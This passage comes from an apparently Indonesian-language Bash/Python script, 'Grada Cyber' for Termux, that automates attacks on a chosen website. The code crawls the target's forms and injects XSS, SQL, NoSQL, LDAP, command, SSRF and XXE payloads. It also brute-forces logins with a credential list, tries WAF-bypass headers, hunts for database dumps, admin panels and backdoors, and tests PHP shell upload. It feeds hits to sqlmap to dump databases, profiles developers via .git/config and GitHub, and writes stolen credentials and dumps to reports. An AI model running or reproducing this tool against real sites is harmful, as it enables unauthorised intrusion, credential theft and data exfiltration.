    if not r: return
    if r.status_code not in (200,206):
        if r.status_code == 403 and site_up:
            for hd in WAF_HEADERS:
                r2 = safe_get(url, headers=hd, allow_redirects=False)
                if r2 and r2.status_code in (200,206):
                    waf_bypass.append((url, hd))
                    write_locked(f_waf, f"WAF BYPASS: {url} -> {hd} (status {r2.status_code})\n")
                    log("WAF-BYPASS", f"[✓] {url} -> {hd}", C["G"])
                    leaks.append(url)
                    write_locked(f_leak, f"\n===== {url} (bypass) =====\n{r2.text[:30000]}\n")
                    live(C["G"], "WAF-BYPASS", f"{url} -> {hd}")
                    break
        return
    body = r.text[:30000]
    sig = SIGS.get(path)
    if sig and not any(s.lower() in body.lower() for s in sig):
        write_locked(f_unv, f"UNVERIFIED-SIG: {url} (tidak cocok signature)\n")
        return
    if url in leaks: return
    leaks.append(url)
    write_locked(f_leak, f"\n===== {url} ({r.status_code}, {len(r.content)}b) =====\n{r.text[:30000]}\n")
    log("FOUND", f"[✓] {url}  ({len(r.content)}b)", C["G"])
    live(C["G"], "LEAK", f"{url} ({len(r.content)}b)")

    # DB
    if path.endswith((".sql",".sql.gz",".sqlite",".db")) or "database" in path:
        ok, sc, rs = verify_db_strict(body)
        if ok:
            db_dumps.append((url, len(r.content), sc, rs))
            write_locked(f_db, f"\n===== DB DUMP: {url} ({len(r.content)}b) =====\nverified score={sc} {rs}\n{body[:50000]}\n")
            log("DB-VERIFIED", f"[✓] {url} score={sc} {rs}", C["G"])
            live(C["G"], "DB", f"{url} size={len(r.content)} score={sc} {rs}")
        else:
            write_locked(f_unv, f"UNVERIFIED-DB: {url} score={sc} {rs}\n")
            log("DB-SUSPECT", f"[?] {url} score={sc} {rs}", C["Y"])

    # ADMIN
    if any(x in path for x in ["/admin","/dashboard","/panel","/cpanel","/wp-admin","/administrator"]):
        ok, reason = is_real_admin_leak(r)
        if ok:
            admin_leaks.append((url, r.status_code, len(r.content), reason))
            write_locked(f_adm, f"\n===== ADMIN VERIFIED: {url} ({r.status_code}, {len(r.content)}b) reason={reason} =====\n{r.text[:15000]}\n")
            log("ADMIN-VERIFIED", f"[✓] {url} {reason}", C["M"])
            live(C["M"], "ADMIN", f"{url} [{r.status_code}] {reason}")
        else:
            write_locked(f_unv, f"UNVERIFIED-ADMIN: {url} reason={reason}\n")
            log("ADMIN-SUSPECT", f"[?] {url} reason={reason}", C["Y"])

    # BACKDOOR
    if any(x in path for x in ["/shell","/cmd","/eval","/backdoor","/upload.php"]):
        ok, reason = is_real_backdoor(url, r)
        if ok:
            backdoors.append((url, reason))
            write_locked(f_bd, f"BACKDOOR VERIFIED: {url} reason={reason}\n{body[:1000]}\n")
            log("BACKDOOR", f"[✓] {url} {reason}", C["R"])
            live(C["R"], "BACKDOOR", f"{url} ({reason})")
        else:
            write_locked(f_unv, f"UNVERIFIED-BACKDOOR: {url} reason={reason}\n")
            log("BACKDOOR-SUSPECT", f"[?] {url} reason={reason}", C["Y"])

def probe_all():
    if not site_up:
        log("PROBE", "skip probe (target offline)", C["R"])
        return
    log("PROBE", f"{len(PATHS)} path -> {BASE}", C["Y"])
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        list(as_completed([ex.submit(probe_one, p) for p in PATHS]))

def kw_scan(url, text):
    low = text.lower()
    for k in KEYWORDS:
        if k in low:
            kw_hits.append((url, k))
            write_locked(f_kw, f"{url} -> {k}\n")
            log("KW", f"'{k}' @ {url}", C["G"])
            return

def extract(url, soup, text):
    links = []
    for a in soup.find_all("a", href=True):
        nxt = urljoin(url, a["href"]).split("#")[0]
        if nxt.startswith("http") and urlparse(nxt).netloc == HOST:
            links.append(nxt)
    for f in soup.find_all("form"):
        action = urljoin(url, f.get("action") or url)
        method = (f.get("method") or "get").lower()
        inputs = [i.get("name") for i in f.find_all(["input","textarea"]) if i.get("name")]
        forms.append({"action":action,"method":method,"inputs":inputs})
        for i in inputs: params.add(i)
    for k in parse_qs(urlparse(url).query): params.add(k)
    for s in soup.find_all("script", src=True): js_files.add(urljoin(url, s["src"]))
    for m in re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", text):
        emails.add(m.lower())
    return links

def reflect_test(a, m, inp):
    if not inp: return
    data = {i: XSS_PAYLOAD for i in inp[:5]}
    r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
    if r and is_real_xss(r.text, XSS_PAYLOAD):
        reflections.append(a); log("XSS", f"[✓] valid @ {a}", C["M"])
        write_locked(f_exp, f"XSS VALID: {a}\n"); write_locked(f_bug, f"BUG XSS: {a}\n")
        live(C["M"], "XSS", f"{a}")
    elif r:
        write_locked(f_unv, f"UNVERIFIED-XSS: {a} (reflected tanpa context)\n")

def sqli_test(a, m, inp):
    if not inp: return
    base = safe_post(a, {i: "test" for i in inp[:3]}) if m=="post" else safe_get(a, params={i: "test" for i in inp[:3]})
    data = {i: SQLI_PAYLOAD for i in inp[:3]}
    r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
    ok, reason = is_real_sqli(base, r)
    if ok:
        sqli.append(a); log("SQLI", f"[✓] {reason} @ {a}", C["R"])
        write_locked(f_exp, f"SQLI VALID ({reason}): {a}\n"); write_locked(f_bug, f"BUG SQLI: {a}\n")
        live(C["R"], "SQLI", f"{a} ({reason})")

def nosql_test(a, m, inp):
    if not inp: return
    for payload in NOSQL_PAYLOADS[:3]:
        data = {}
        for i in inp[:3]:
            if "user" in i.lower() or "email" in i.lower(): data[i] = {"$ne": ""}
            elif "pass" in i.lower(): data[i] = {"$ne": ""}
            else: data[i] = payload
        r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
        if r and any(e in r.text.lower() for e in NOSQL_ERRORS):
            nosqli.append(a); log("NOSQLI", f"[✓] @ {a}", C["R"])
            write_locked(f_adv, f"NoSQLi @ {a}\n"); write_locked(f_bug, f"BUG NOSQLI: {a}\n")
            live(C["R"], "NOSQLI", a)
            return

def ldap_test(a, m, inp):
    if not inp: return
    for payload in LDAP_PAYLOADS[:2]:
        data = {i: payload for i in inp[:3]}
        r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
        if r and any(e in r.text.lower() for e in LDAP_ERRORS):
            ldapi.append(a); log("LDAPI", f"[✓] @ {a}", C["R"])
            write_locked(f_adv, f"LDAP Injection @ {a}\n"); write_locked(f_bug, f"BUG LDAPI: {a}\n")
            live(C["R"], "LDAPI", a)
            return

def rce_test(a, m, inp):
    if not inp: return
    for payload in RCE_PAYLOADS[:3]:
        data = {i: payload for i in inp[:3]}
        r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
        if r and any(mk in r.text for mk in RCE_MARKERS):
            rce.append((a, payload)); log("RCE", f"[✓] {payload} @ {a}", C["R"])
            write_locked(f_adv, f"RCE: {a} payload={payload}\n"); write_locked(f_bug, f"BUG RCE: {a}\n")
            live(C["R"], "RCE", f"{a} payload={payload}")
            return

def ssrf_test(a, m, inp):
    if not inp: return
    for payload in SSRF_PAYLOADS[:2]:
        data = {i: payload for i in inp[:3]}
        r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
        if r and any(mk in r.text for mk in SSRF_MARKERS):
            ssrf.append((a, payload)); log("SSRF", f"[✓] {payload} @ {a}", C["R"])
            write_locked(f_adv, f"SSRF: {a} payload={payload}\n"); write_locked(f_bug, f"BUG SSRF: {a}\n")
            live(C["R"], "SSRF", f"{a} payload={payload}")
            return

def xxe_test(a, m, inp):
    if not inp: return
    headers = {"Content-Type": "application/xml"}
    r = safe_post(a, XXE_PAYLOAD, headers=headers) if m=="post" else safe_get(a, data=XXE_PAYLOAD, headers=headers)
    if r and "root:x:0:0" in r.text:
        xxe.append(a); log("XXE", f"[✓] @ {a}", C["R"])
        write_locked(f_adv, f"XXE: {a}\n"); write_locked(f_bug, f"BUG XXE: {a}\n")
        live(C["R"], "XXE", a)

def creds_test(a, m, inp):
    if not inp: return
    usr = next((i for i in inp if any(x in i.lower() for x in ["user","name","login","email"])), None)
    pwd = next((i for i in inp if any(x in i.lower() for x in ["pass","pwd"])), None)
    if not usr or not pwd: return
    for u,p in CREDS[:12]:
        data = {usr:u, pwd:p}
        for extra in inp:
            if extra not in data: data[extra] = ""
        r = safe_post(a, data) if m=="post" else safe_get(a, params=data)
        if not r: continue
        if r.status_code in (301,302):
            loc = r.headers.get("Location","").lower()
            if "login" not in loc and "signin" not in loc and ("admin" in loc or "dashboard" in loc or "home" in loc):
                creds_found.append((a, u, p))
                write_locked(f_cred, f"{a} | {u}:{p}\n")
                write_locked(f_exp, f"CRED HIT: {a} -> {u}:{p}\n")
                write_locked(f_bug, f"BUG CRED-BRUTE: {a} -> {u}:{p}\n")
                log("CRED-HIT", f"[✓] {u}:{p} @ {a}", C["G"])
                live(C["G"], "CRED", f"{a} | {u}:{p}")
                return

def php2shell_test(a, inp):
    if not inp: return
    token = "ZEKAI_VERIFY_" + str(random.randint(10000,99999))
    payload = f"<?php echo '{token}'; ?>"
    data = {i: payload for i in inp[:3]}
    r = safe_post(a, data)
    if r and token in r.text:
        shell_uploads.append((a, "verified", token))
        write_locked(f_bd, f"SHELL UPLOAD VERIFIED: {a} token={token}\n")
        log("SHELL", f"[✓] verified @ {a} token={token}", C["R"])
        live(C["R"], "SHELL", f"{a} (verified)")

probe_all()

if site_up:
    queue = [(TARGET, 0)]
    log("CRAWL", f"mulai crawl dari {TARGET} (workers={WORKERS}, delay={DELAY}s)", C["C"])
    while queue and len(visited) < MAX_PAGES:
        url, depth = queue.pop(0)
        n = norm(url)
        if n in visited: continue
        visited.add(n)
        r = safe_get(url)
        if not r or r.status_code != 200: continue
        ct = r.headers.get("Content-Type","")
        if "text/html" not in ct: continue
        write_locked(f_urls, f"{url}\n")
        log("URL", f"[✓] {url} ({len(r.content)}b)", C["G"])
        soup = BeautifulSoup(r.text, "html.parser")
        kw_scan(url, r.text)
        bug_scan(url, r)
        links = extract(url, soup, r.text)
        for f in forms[-3:]:
            reflect_test(f["action"], f["method"], f["inputs"])
            sqli_test(f["action"], f["method"], f["inputs"])
            nosql_test(f["action"], f["method"], f["inputs"])
            ldap_test(f["action"], f["method"], f["inputs"])
            rce_test(f["action"], f["method"], f["inputs"])
            ssrf_test(f["action"], f["method"], f["inputs"])
            xxe_test(f["action"], f["method"], f["inputs"])
            creds_test(f["action"], f["method"], f["inputs"])
            php2shell_test(f["action"], f["inputs"])
        if depth < 3:
            for l in links:
                if norm(l) not in visited: queue.append((l, depth+1))
else:
    log("CRAWL", "skip crawl (target offline)", C["R"])

with f_ex as f:
    f.write(f"# WEB OSINT report {datetime.now()}\n")
    f.write(f"# target: {TARGET}\n# site_up: {site_up}\n# waf: {waf_detected}\n\n[emails]\n")
    for e in sorted(emails): f.write(f"{e}\n")
    f.write("\n[params]\n")
    for p in sorted(params): f.write(f"{p}\n")
    f.write("\n[forms]\n")
    for fm in forms: f.write(f"{fm['method'].upper()} {fm['action']} -> {fm['inputs']}\n")
    f.write("\n[js]\n")
    for j in sorted(js_files): f.write(f"{j}\n")

log("VERIFY", "verifikasi final...", C["Y"])
with open(f"{OUTDIR}/verified_data.txt","w",encoding="utf-8") as fv:
    fv.write(f"# VERIFIED DATA - {TARGET}\n# time: {datetime.now()}\n\n")
    if db_dumps:
        fv.write("[DB VERIFIED]\n")
        for u,sz,sc,rs in db_dumps: fv.write(f"{u} size={sz} score={sc} reasons={rs}\n")
    if admin_leaks:
        fv.write("\n[ADMIN VERIFIED]\n")
        for u,sc,ln,reason in admin_leaks: fv.write(f"{u} [{sc}] {ln}b reason={reason}\n")
    if creds_found:
        fv.write("\n[CREDENTIALS VERIFIED]\n")
        for a,u,p in creds_found: fv.write(f"{a} | {u}:{p}\n")
    if backdoors:
        fv.write("\n[BACKDOORS VERIFIED]\n")
        for u,reason in backdoors: fv.write(f"{u} reason={reason}\n")
    if shell_uploads:
        fv.write("\n[SHELL VERIFIED]\n")
        for u,n,tok in shell_uploads: fv.write(f"{u} ({n}) token={tok}\n")
    if sqli:
        fv.write("\n[SQLI VERIFIED]\n")
        for u in sqli: fv.write(f"{u}\n")
    if reflections:
        fv.write("\n[XSS VERIFIED]\n")
        for u in reflections: fv.write(f"{u}\n")

rep("\n\n" + "="*60 + "\n")
rep("             GRADA CYBER - LAPORAN LENGKAP\n")
rep("="*60 + "\n")
rep(f"Target : {TARGET}\n")
rep(f"Status : {'ONLINE' if site_up else 'OFFLINE'}\n")
rep(f"WAF    : {waf_detected or 'none'}\n")
rep(f"Pages  : {len(visited)}\n")
rep(f"Workers: {WORKERS}  Delay: {DELAY}s  MaxPages: {MAX_PAGES}\n")
rep(f"Time   : {datetime.now()}\n\n")

rep("[1] CREDENTIAL BERHASIL\n")
if creds_found:
    for a,u,p in creds_found: rep(f"  LOGIN : {a}\n  USER  : {u}\n  PASS  : {p}\n  ---\n")
else: rep("  (tidak ada)\n")

rep("\n[2] ADMIN DASHBOARD BOCOR (VERIFIED)\n")
if admin_leaks:
    for u,sc,ln,reason in admin_leaks: rep(f"  {u} [{sc}] {ln}b reason={reason}\n")
else: rep("  (tidak ada)\n")

rep("\n[3] DATABASE DUMP VERIFIED\n")
if db_dumps:
    for u,sz,sc,rs in db_dumps: rep(f"  {u} size={sz} score={sc} {rs}\n")
else: rep("  (tidak ada)\n")

rep("\n[4] BACKDOOR VERIFIED (exec-proof)\n")
if backdoors:
    for u,reason in backdoors: rep(f"  {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[5] SHELL UPLOAD VERIFIED\n")
if shell_uploads:
    for u,n,tok in shell_uploads: rep(f"  {u} ({n}) token={tok}\n")
else: rep("  (tidak ada)\n")

rep("\n[6] SQLI / XSS VERIFIED\n")
if sqli:
    for u in sqli: rep(f"  SQLI : {u}\n")
if reflections:
    for u in reflections: rep(f"  XSS  : {u}\n")
if not (sqli or reflections): rep("  (tidak ada)\n")

rep("\n[7] ADVANCED INJECTION\n")
if nosqli:
    for u in nosqli: rep(f"  NOSQLI : {u}\n")
if ldapi:
    for u in ldapi: rep(f"  LDAPI  : {u}\n")
if rce:
    for a,p in rce: rep(f"  RCE    : {a} payload={p}\n")
if ssrf:
    for a,p in ssrf: rep(f"  SSRF   : {a} payload={p}\n")
if xxe:
    for u in xxe: rep(f"  XXE    : {u}\n")
if not (nosqli or ldapi or rce or ssrf or xxe): rep("  (tidak ada)\n")

rep("\n[8] WAF BYPASS\n")
if waf_bypass:
    for u,hd in waf_bypass: rep(f"  {u} -> {hd}\n")
else: rep("  (tidak ada)\n")

rep("\n[9] BUG / CELAH\n")
if bug_report:
    for u,i in bug_report: rep(f"  {u} -> {i}\n")
else: rep("  (tidak ada)\n")

rep("\n[10] LEAKS / FILE SENSITIF (signature-verified)\n")
if leaks:
    for u in leaks: rep(f"  {u}\n")
else: rep("  (tidak ada)\n")

rep("\n[11] EMAILS\n")
if emails:
    for e in sorted(emails): rep(f"  {e}\n")
else: rep("  (tidak ada)\n")

rep("\n[12] PARAMS\n")
if params:
    for p in sorted(params): rep(f"  {p}\n")
else: rep("  (tidak ada)\n")

rep("\n[13] FORMS\n")
if forms:
    for fm in forms: rep(f"  {fm['method'].upper()} {fm['action']} -> {fm['inputs']}\n")
else: rep("  (tidak ada)\n")

rep("\n[14] UNVERIFIED (tidak lolos validasi)\n")
with open(f"{OUTDIR}/unverified.txt") as fu:
    unv_content = fu.read()
    if unv_content.strip():
        rep(unv_content)
    else:
        rep("  (tidak ada)\n")

summary = {
    "target": TARGET, "up": site_up, "waf": waf_detected,
    "pages": len(visited), "leaks": len(leaks), "kw": len(kw_hits),
    "emails": len(emails), "params": len(params), "forms": len(forms),
    "xss": len(reflections), "sqli": len(sqli), "nosqli": len(nosqli),
    "ldapi": len(ldapi), "rce": len(rce), "ssrf": len(ssrf), "xxe": len(xxe),
    "admin": len(admin_leaks), "db": len(db_dumps), "backdoor": len(backdoors),
    "shell": len(shell_uploads), "waf_bypass": len(waf_bypass),
    "bug": len(bug_report), "creds": len(creds_found)
}
with open(f"{OUTDIR}/.summary.json","w") as fs:
    json.dump(summary, fs)

print()
print(f"{C['M']}  ============== GRADA CYBER SUMMARY =============={C['X']}")
print(f"  target   : {TARGET}  ({'ONLINE' if site_up else 'OFFLINE/TIMEOUT'})")
print(f"  waf      : {waf_detected or 'none'}")
print(f"  workers  : {WORKERS}  delay: {_current_delay:.2f}s  pages: {len(visited)}")
print(f"  leaks    : {len(leaks)}")
print(f"  admin    : {len(admin_leaks)} (verified)")
print(f"  database : {len(db_dumps)} (verified)")
print(f"  creds    : {len(creds_found)} (verified)")
print(f"  sqli     : {len(sqli)} (verified)")
print(f"  xss      : {len(reflections)} (verified)")
print(f"  nosqli   : {len(nosqli)}")
print(f"  ldapi    : {len(ldapi)}")
print(f"  rce      : {len(rce)}")
print(f"  ssrf     : {len(ssrf)}")
print(f"  xxe      : {len(xxe)}")
print(f"  shell    : {len(shell_uploads)} (verified)")
print(f"  backdoor : {len(backdoors)} (verified)")
print(f"  wafbypass: {len(waf_bypass)}")
print(f"  bugs     : {len(bug_report)}")
print(f"{C['M']}  ================================================{C['X']}")
if creds_found:
    print(f"\n{C['G']}  CREDENTIALS (VERIFIED):{C['X']}")
    for a,u,p in creds_found: print(f"    {a} | {u}:{p}")
if admin_leaks:
    print(f"\n{C['M']}  ADMIN LEAKS (VERIFIED):{C['X']}")
    for u,sc,ln,reason in admin_leaks[:10]: print(f"    {u} [{sc}] {reason}")
if db_dumps:
    print(f"\n{C['G']}  DB DUMPS (VERIFIED):{C['X']}")
    for u,sz,sc,rs in db_dumps: print(f"    {u} size={sz} score={sc} {rs}")
if backdoors:
    print(f"\n{C['R']}  BACKDOORS (VERIFIED):{C['X']}")
    for u,reason in backdoors: print(f"    {u} ({reason})")
if shell_uploads:
    print(f"\n{C['R']}  SHELL (VERIFIED):{C['X']}")
    for u,n,tok in shell_uploads: print(f"    {u} ({n}) token={tok}")
if leaks:
    print(f"\n{C['G']}  LEAKS:{C['X']}")
    for u in leaks[:20]: print(f"    {u}")
print(f"\n  {C['G']}LAPORAN LENGKAP : ./{REPORT}{C['X']}")
print(f"  {C['D']}UNVERIFIED      : ./{OUTDIR}/unverified.txt{C['X']}")
PYEOF
    cp -f "$REPORT" "$OUTDIR/grada_cyber.txt" 2>/dev/null || true
}

run_external_tools() {
    log "TOOLS" "external tools (Termux)..." "$C"
    if command -v sqlmap >/dev/null 2>&1 && [ -s "$OUTDIR/exploit_log.txt" ]; then
        local url_sqli
        url_sqli=$(grep "SQLI VALID" "$OUTDIR/exploit_log.txt" 2>/dev/null | head -1 | awk '{print $NF}')
        if [ -n "$url_sqli" ]; then
            log "SQLMAP" "dump via sqlmap..." "$Y"
            sqlmap -u "$url_sqli" --batch --level=2 --risk=1 --dbs --output-dir="$OUTDIR/sqlmap" 2>/dev/null >> "$OUTDIR/database_dump.txt"
            log "SQLMAP" "selesai" "$G"
        fi
    fi
    log "TOOLS" "ffuf/nikto/whatweb di-skip di Termux (opsional)" "$D"
}

run_github() {
    log "GITHUB" "developer discovery..." "$C"
    local domain short out dev_out
    domain=$(echo "$TARGET" | sed -E 's#^https?://##; s#/.*$##')
    short=$(echo "$domain" | sed -E 's/\.[a-z]+$//')
    out="$OUTDIR/github.txt"
    dev_out="$OUTDIR/developer_found.txt"

    log "GIT" ".git/config leak..." "$Y"
    local gitcfg
    gitcfg=$(curl -s --connect-timeout 6 "$TARGET/.git/config" 2>/dev/null)
    if echo "$gitcfg" | grep -qi "repositoryformatversion"; then
        echo "$gitcfg" | grep -E "url =|email|name" >> "$dev_out"
        echo "$gitcfg" | grep -oE 'github\.com[:/][^/ ]+' | sed -E 's#.*github\.com[:/]##' | awk -F'/' '{print $1}' | sort -u | while read -r u; do
            [ -n "$u" ] && echo "[GIT] github user: $u" >> "$dev_out"
        done
    fi

    log "API" "search github..." "$Y"
    for q in "$domain" "${short}"; do
        local resp
        resp=$(curl -s -H "Accept: application/vnd.github+json" \
            "https://api.github.com/search/repositories?q=${q}&per_page=10" 2>/dev/null)
        echo "$resp" | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
for it in d.get("items",[]):
    owner=(it.get("owner") or {}).get("login","")
    print(f"[REPO] {owner}/{it.get(\"name\",\"\")}  {it.get(\"html_url\",\"\")}")
' >> "$out" 2>/dev/null

        resp=$(curl -s -H "Accept: application/vnd.github+json" \
            "https://api.github.com/search/commits?q=${q}&per_page=10" 2>/dev/null)
        echo "$resp" | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
for it in d.get("items",[])[:10]:
    c=it.get("commit",{}); au=c.get("author",{})
    print(f"[COMMIT] {au.get(\"name\",\"\")} <{au.get(\"email\",\"\")}>  {it.get(\"html_url\",\"\")}")
' >> "$out" 2>/dev/null
    done

    log "PROFILE" "enrich user..." "$Y"
    if [ -s "$dev_out" ]; then
        grep -oE 'github\.com/[A-Za-z0-9_.-]+' "$dev_out" 2>/dev/null | \
        sed 's#github\.com/##' | sort -u | head -5 | while read -r u; do
            [ -z "$u" ] && continue
            curl -s -H "Accept: application/vnd.github+json" \
                "https://api.github.com/users/${u}" 2>/dev/null | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
print(f"[PROFILE] {d.get(\"login\",\"\")} name={d.get(\"name\",\"\")} bio={d.get(\"bio\",\"\")}")
' >> "$dev_out" 2>/dev/null
        done
    fi

    {
        echo ""
        echo "=== GITHUB DEVELOPER DISCOVERY ==="
        cat "$out" 2>/dev/null
        echo ""
        echo "=== DEVELOPER FOUND ==="
        cat "$dev_out" 2>/dev/null
    } >> "$REPORT"

    echo -e "${G}  [+] github    -> ./${OUTDIR}/github.txt${X}"
    echo -e "${G}  [+] developer -> ./${OUTDIR}/developer_found.txt${X}"
    echo ""
}

has_content() {
    local f="$OUTDIR/$1"
    [ -s "$f" ] && [ "$(grep -cv '^[[:space:]]*$' "$f" 2>/dev/null || echo 0)" -gt 0 ]
}

summary() {
    local d="$OUTDIR"
    echo -e "${M}  ============================================================${X}"
    echo -e "${M}   GRADA CYBER (TERMUX) selesai  |  target: ${TARGET}${X}"
    echo -e "${M}  ============================================================${X}"
    has_content "verified_data.txt"  && echo -e "  ${G}verified_data.txt${X}  : hasil verifikasi final"
    has_content "database_dump.txt" && echo -e "  ${G}database_dump.txt${X} : auto dump database (verified)"
    has_content "admin_leaks.txt"   && echo -e "  ${G}admin_leaks.txt${X}   : admin dashboard bocor (verified)"
    has_content "creds_found.txt"   && echo -e "  ${G}creds_found.txt${X}   : credential berhasil"
    has_content "backdoor_shell.txt"&& echo -e "  ${G}backdoor_shell.txt${X}: backdoor & shell verified"
    has_content "bug_report.txt"    && echo -e "  ${G}bug_report.txt${X}    : bug & celah"
    has_content "exploit_log.txt"   && echo -e "  ${G}exploit_log.txt${X}   : xss/sqli/creds hit"
    has_content "unverified.txt"    && echo -e "  ${Y}unverified.txt${X}    : temuan tidak lolos verifikasi"
    has_content "github.txt"        && echo -e "  ${G}github.txt${X}        : developer / repo"
    has_content "developer_found.txt" && echo -e "  ${G}developer_found.txt${X}: developer discovery"
    echo ""
    if [ -s "$REPORT" ]; then
        echo -e "  ${G}${REPORT}${X} : LAPORAN LENGKAP SEMUA HASIL"
        echo -e "  ${D}  -> ./${REPORT}${X}"
        echo -e "  ${D}  -> ./${OUTDIR}/grada_cyber.txt${X}"
    fi
    echo ""
    echo -e "${D}  developer : ${AUTHOR}${X}"
    echo -e "${D}  org       : ${ORG}${X}"
    echo ""
}

clear 2>/dev/null || true
banner
check_deps_termux
ask_target

log "INIT" "target=$TARGET  pages=$MAX_PAGES  workers=$WORKERS  delay=${DELAY}s" "$C"
echo ""
run_engine
echo ""
run_external_tools
echo ""
run_github
echo ""
summary
